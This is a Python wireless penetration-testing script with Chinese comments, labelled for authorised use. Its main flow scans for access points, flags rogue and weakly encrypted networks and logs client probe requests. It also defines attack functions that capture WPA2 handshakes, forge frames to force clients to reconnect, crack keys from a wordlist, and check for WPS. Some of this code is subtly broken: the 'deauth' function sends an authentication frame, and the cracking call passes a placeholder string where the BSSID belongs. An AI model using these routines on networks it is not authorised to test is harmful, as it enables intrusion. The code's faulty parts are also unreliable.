#!/usr/bin/env python3
# 仅适用于授权渗透测试和实验室环境
"""无线网络渗透测试代理 — 使用 Scapy 和 aircrack-ng 测试 WiFi 安全性。"""

import json
import logging
import argparse
import subprocess
from datetime import datetime

from scapy.all import (
    Dot11, Dot11Beacon, Dot11Elt, Dot11ProbeReq, Dot11Auth,
    sniff, RadioTap, sendp, conf,
)

logging.basicConfig(level=logging.INFO, format="%(asctime)s [%(levelname)s] %(message)s")
logger = logging.getLogger(__name__)


def scan_access_points(interface, duration=30):
    """通过捕获信标帧扫描 WiFi 接入点。"""
    access_points = {}

    def beacon_handler(pkt):
        if pkt.haslayer(Dot11Beacon):
            bssid = pkt[Dot11].addr2
            if bssid not in access_points:
                ssid = pkt[Dot11Elt].info.decode("utf-8", errors="ignore")
                stats = pkt[Dot11Beacon].network_stats()
                access_points[bssid] = {
                    "ssid": ssid,
                    "bssid": bssid,
                    "channel": stats.get("channel", 0),
                    "crypto": list(stats.get("crypto", set())),
                    "signal": pkt.dBm_AntSignal if hasattr(pkt, "dBm_AntSignal") else None,
                }

    logger.info("正在 %s 上扫描接入点，持续 %d 秒", interface, duration)
    sniff(iface=interface, prn=beacon_handler, timeout=duration, store=False)
    logger.info("已发现 %d 个接入点", len(access_points))
    return list(access_points.values())


def detect_rogue_aps(discovered_aps, known_ssids, known_bssids):
    """通过与已知基础设施对比检测恶意接入点。"""
    rogues = []
    for ap in discovered_aps:
        if ap["ssid"] in known_ssids and ap["bssid"] not in known_bssids:
            ap["rogue_reason"] = "已知 SSID 但 BSSID 未知（疑似 Evil Twin 攻击）"
            rogues.append(ap)
            logger.warning("检测到恶意 AP：SSID=%s BSSID=%s", ap["ssid"], ap["bssid"])
    return rogues


def detect_weak_encryption(access_points):
    """识别使用弱加密或无加密的接入点。"""
    weak = []
    for ap in access_points:
        crypto = ap.get("crypto", [])
        if not crypto or "OPN" in crypto:
            ap["weakness"] = "开放网络 — 无加密"
            weak.append(ap)
        elif "WEP" in str(crypto):
            ap["weakness"] = "WEP 加密 — 极易破解"
            weak.append(ap)
        elif "WPA" in str(crypto) and "WPA2" not in str(crypto):
            ap["weakness"] = "仅 WPA1 — 存在 TKIP 攻击风险"
            weak.append(ap)
    logger.info("发现 %d 个使用弱加密的 AP", len(weak))
    return weak


def capture_handshake(interface, target_bssid, channel, output_file, duration=60):
    """使用 airodump-ng 捕获 WPA2 四次握手包。"""
    set_channel_cmd = ["iwconfig", interface, "channel", str(channel)]
    subprocess.run(set_channel_cmd, capture_output=True)

    cmd = [
        "airodump-ng", "--bssid", target_bssid, "--channel", str(channel),
        "--write", output_file, "--output-format", "pcap",
        interface,
    ]
    logger.info("正在捕获 %s 在信道 %d 上的握手包", target_bssid, channel)
    try:
        subprocess.run(cmd, timeout=duration, capture_output=True)
    except subprocess.TimeoutExpired:
        pass
    return f"{output_file}-01.cap"


def send_deauth(interface, target_bssid, client_mac="FF:FF:FF:FF:FF:FF", count=5):
    """发送解认证帧强制客户端重新连接以捕获握手包。"""
    dot11 = Dot11(addr1=client_mac, addr2=target_bssid, addr3=target_bssid)
    frame = RadioTap() / dot11 / Dot11Auth(algo=0, seqnum=1, status=0)
    sendp(frame, iface=interface, count=count, inter=0.1, verbose=False)
    logger.info("已向 %s 发送 %d 个解认证帧（客户端：%s）", target_bssid, count, client_mac)


def crack_handshake(cap_file, wordlist):
    """使用 aircrack-ng 尝试破解 WPA2 握手包。"""
    cmd = ["aircrack-ng", "-w", wordlist, "-b", "target_bssid", cap_file]
    result = subprocess.run(cmd, capture_output=True, text=True, timeout=3600)
    if "KEY FOUND" in result.stdout:
        key_line = [l for l in result.stdout.split("\n") if "KEY FOUND" in l]
        if key_line:
            logger.info("WPA2 密钥已破解：%s", key_line[0])
            return {"cracked": True, "key": key_line[0]}
    return {"cracked": False}


def detect_client_probes(interface, duration=30):
    """捕获探测请求以识别客户端侧漏洞。"""
    probes = []

    def probe_handler(pkt):
        if pkt.haslayer(Dot11ProbeReq):
            ssid = pkt[Dot11Elt].info.decode("utf-8", errors="ignore") if pkt.haslayer(Dot11Elt) else ""
            if ssid:
                probes.append({
                    "client_mac": pkt[Dot11].addr2,
                    "probed_ssid": ssid,
                })

    sniff(iface=interface, prn=probe_handler, timeout=duration, store=False)
    unique_clients = len(set(p["client_mac"] for p in probes))
    logger.info("已捕获来自 %d 个客户端的 %d 个探测请求", unique_clients, len(probes))
    return probes


def check_wps_enabled(interface, target_bssid):
    """使用 wash 检查目标 AP 是否启用了 WPS。"""
    cmd = ["wash", "-i", interface, "-C"]
    try:
        result = subprocess.run(cmd, capture_output=True, text=True, timeout=30)
        if target_bssid.upper() in result.stdout.upper():
            logger.warning("%s 已启用 WPS — 存在 Reaver 攻击风险", target_bssid)
            return True
    except (subprocess.TimeoutExpired, FileNotFoundError):
        pass
    return False


def generate_report(access_points, rogues, weak_crypto, client_probes):
    """生成无线渗透测试报告。"""
    report = {
        "timestamp": datetime.utcnow().isoformat(),
        "access_points": access_points,
        "rogue_aps": rogues,
        "weak_encryption": weak_crypto,
        "client_probes": client_probes[:50],
        "summary": {
            "total_aps": len(access_points),
            "rogue_aps": len(rogues),
            "weak_crypto_aps": len(weak_crypto),
            "clients_probing": len(set(p["client_mac"] for p in client_probes)),
        },
    }
    print(f"无线渗透测试报告：{len(access_points)} 个 AP，{len(rogues)} 个恶意 AP，{len(weak_crypto)} 个弱加密")
    return report


def main():
    parser = argparse.ArgumentParser(description="无线网络渗透测试代理")
    parser.add_argument("--interface", required=True, help="处于监控模式的无线网卡接口")
    parser.add_argument("--duration", type=int, default=30, help="扫描持续时间（秒）")
    parser.add_argument("--known-ssids", nargs="*", default=[], help="已知合法 SSID 列表")
    parser.add_argument("--known-bssids", nargs="*", default=[], help="已知合法 BSSID 列表")
    parser.add_argument("--output", default="wireless_pentest_report.json")
    args = parser.parse_args()

    aps = scan_access_points(args.interface, args.duration)
    rogues = detect_rogue_aps(aps, set(args.known_ssids), set(args.known_bssids))
    weak = detect_weak_encryption(aps)
    probes = detect_client_probes(args.interface, args.duration)

    report = generate_report(aps, rogues, weak, probes)
    with open(args.output, "w") as f:
        json.dump(report, f, indent=2)
    logger.info("报告已保存至 %s", args.output)


if __name__ == "__main__":
    main()
